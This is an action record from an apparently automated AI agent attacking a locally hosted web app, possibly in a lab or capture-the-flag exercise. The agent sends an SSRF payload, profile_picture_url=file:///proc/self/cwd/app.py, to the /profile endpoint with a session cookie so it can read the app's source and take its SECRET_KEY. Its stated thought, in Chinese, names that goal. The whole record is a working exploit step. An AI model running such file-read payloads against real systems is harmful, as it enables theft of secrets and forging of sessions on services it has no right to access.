# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 通过/proc/self/cwd读取app.py源码获取SECRET_KEY

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, read /proc/self/cwd/app.py to get SECRET_KEY from source code","directly_call_identifier":"ssrf_read_app_source","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"first_name=Test\u0026last_name=User\u0026email=test@example.com\u0026profile_picture_url=file:///proc/self/cwd/app.py","content-type":"application/x-www-form-urlencoded","headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3R1c2VyIn0.apTpHw.c7-Gw8_bZzuEJD5ZLl5nZFlEZ8w","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32794/profile"},"human_readable_thought":"通过/proc/self/cwd读取app.py源码获取SECRET_KEY"}
```

